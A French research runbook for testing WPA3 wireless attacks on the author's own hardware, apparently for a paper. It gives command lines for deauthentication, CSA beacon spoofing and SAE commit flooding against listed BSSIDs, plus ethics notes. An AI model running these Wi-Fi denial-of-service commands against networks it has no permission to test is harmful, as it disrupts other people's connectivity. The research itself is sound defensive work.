# RUNBOOK — Expérimentation WPA3 (CSA + SAE) avec matériel réel

> Banc réel relevé le 2026-06-15. Toutes les attaques sur **ton propre matériel**.
> Mesure = vérité-terrain locale (la victime est la carte Intel de cette machine).

## 1. Matériel et rôles

| Rôle | Interface | Détail |
|------|-----------|--------|
| **Attaquant** | `wlx00c0cab5823c` | Alfa AWUS036AXML (MT7921AU), monitor + injection |
| **Victime** | `wlp0s20f3` | Intel AX201 — connectée à la cible, ses events `iw` = mesure |
| **AP contrôlée** | `wlan_ap` (à créer) | hostapd WPA3-SAE+MFP sur un 2e radio / RPi |

## 2. Cibles réelles

| Cible | BSSID | Canal | Sécurité | Usage |
|-------|-------|-------|----------|-------|
| Mesh Green #1 | `00:0A:52:08:B3:F6` | 1 (2.4) | WPA2 | CSA + cascade (mesh intact) |
| Mesh Green #2 | `00:0A:52:09:5D:F4` | 1 (2.4) | WPA2 | cascade mesh |
| Mesh Green #3 | `00:0A:52:09:5D:DC` | 1 (2.4) | WPA2 | cascade mesh |
| SFR 2.4 | `D8:78:7F:C7:60:B0` | 6 | WPA1/2 | baseline deauth + CSA |
| SFR WPA3 | `DA:78:7F:C7:60:B6` | 100 (5) | **WPA2/WPA3 trans.** | CSA vs WPA3 réel |
| hostapd test | (MAC de `wlan_ap`) | 1 ou 36 | 4 configs | preuve bypass MFP + SAE flood |

> ⚠️ Le mesh RAI6Green N'EST PAS reconfiguré (cf. `rai6green_backup/INVENTAIRE_AVANT_TEST.md`).

## 3. Préparation (une fois)

```bash
cd testbed/scripts
mkdir -p ../results
# NE PAS faire `airmon-ng check kill` : ça tue NetworkManager et déconnecte la VICTIME.
# On dit seulement à NM de lâcher l'Alfa (attaquant), la victime Intel reste gérée+connectée :
sudo nmcli device set wlx00c0cab5823c managed no
```

Avant chaque test : connecte la **victime** (Intel) à la cible voulue (clic NetworkManager),
puis vérifie l'association + MFP :
```bash
iw dev wlp0s20f3 link
wpa_cli -i wlp0s20f3 status | grep -E "pmf|key_mgmt"   # pmf=2 => MFP requis (WPA3)
```

## 4. TEST 0 — Deauth classique (baseline)

But : montrer que MFP bloque le deauth en WPA3 mais pas en WPA2.

```bash
sudo python3 run_experiment.py --attack deauth --stop-on-first \
  -i wlx00c0cab5823c --victim wlp0s20f3 \
  -b <bssid_cible> -c <canal> --client <MAC_victime> \
  --trials 30 -o ../results/deauth_<cible>_<config>.csv
```
Attendu : WPA2 sans MFP → déconnecte ; WPA3/MFP → aucun effet.
`--stop-on-first` garde E0 dans le régime arrêt-au-premier-événement (sinon le défaut
fenêtre 15 s change `frames_total`/`recovery_time_s`). Note : la refonte resserre
`disconnected` aux seules vraies évictions iw (les arrêts ping/link-only → `service_loss`),
donc un baseline antérieur dont la déco venait d'un timing ping peut lire 0/30 au re-run.

## 5. TEST 1 — CSA Beacon Spoofing (attaque phare)

But : déconnexion même MFP actif (beacons non protégés en 2.4/5 GHz).

Mesh Green (WPA2, ch1 → bascule ch11) :
```bash
sudo python3 run_experiment.py --attack csa \
  -i wlx00c0cab5823c --victim wlp0s20f3 \
  -b 00:0A:52:08:B3:F6 -s gnyoi.com -c 1 --target-channel 11 \
  --trials 30 -o ../results/csa_gnyoi_wpa2.csv
```

SFR WPA3 transition (ch100 → bascule ch36) — connecte d'abord la victime au BSSID WPA3 :
```bash
sudo python3 run_experiment.py --attack csa \
  -i wlx00c0cab5823c --victim wlp0s20f3 \
  -b DA:78:7F:C7:60:B6 -s SFR_60AF -c 100 --target-channel 36 \
  --trials 30 -o ../results/csa_sfr_wpa3.csv
```

hostapd MFP=required (preuve formelle du bypass) :
```bash
sudo python3 run_experiment.py --attack csa \
  -i wlx00c0cab5823c --victim wlp0s20f3 \
  -b <MAC_wlan_ap> -s TestNet_CSNET -c 1 --target-channel 11 \
  --trials 30 -o ../results/csa_hostapd_wpa3mfp.csv
```
Le script clone le vrai beacon de la cible puis y insère l'IE CSA (mode fiable).

**Mode de mesure (important).** Par DÉFAUT le script injecte sur toute une fenêtre
(`--window 15`) et sépare 3 claims : (a) réaction CSA = `time_to_reaction_s`,
(b) vraie déconnexion = `time_to_disconnect_s`/`disc_reason`/`disc_origin`,
(c) DoS service = `service_down_pct`/`longest_outage_s`/`n_outages` (vérité-terrain ping).
La colonne `frames_before_disconnect` = nb de trames injectées à l'instant de la
*déconnexion* (snapshot), pas de la réaction.
Pour reproduire l'ancien chiffre « nb beacons jusqu'à réaction » (arrêt au premier
événement), ajouter **`--stop-on-first`**.
Sortie : réaction %, déco %, temps-jusqu'à-réaction/déco, %service-down, outage max, recovery.

## 6. TEST 2 — SAE Commit Flooding (DoS, courbe CPU)

But : seuil de DoS + CPU=f(débit) sur cible embarquée vs standard.
**Uniquement sur ta propre AP hostapd WPA3** (le mesh n'est pas une cible SAE).

1. Lance l'AP test (sur le 2e radio / RPi) :
```bash
sudo hostapd -B ./hostapd_wpa3.conf       # éditer interface= et sae_password
```
2. Floode en rampe + lis le CPU de l'AP par SSH :
```bash
sudo python3 sae_flood.py -i wlx00c0cab5823c \
  -b <MAC_wlan_ap> -c 1 --threshold-test --reflect-token \
  --ap-ssh root@<ip_ap> -o ../results/sae_flood_iotap.csv
```
Pendant le flood, tente de connecter un client neuf : noter le débit (fps) à partir
duquel l'association SAE échoue >95% du temps = seuil DoS.

## 7. Après les tests

```bash
sudo airmon-ng stop wlx00c0cab5823cmon 2>/dev/null
sudo systemctl restart NetworkManager
```
Les CSV de `results/` alimenteront la Section V (Results) et le tableau comparatif
du papier (`main.tex`, `tab:comparison`).

## Éthique
Matériel personnel uniquement. Ne pas affecter les voisins : préférer une pièce isolée /
faible puissance, et limiter la durée des injections. Le mesh RAI6Green reste intact.
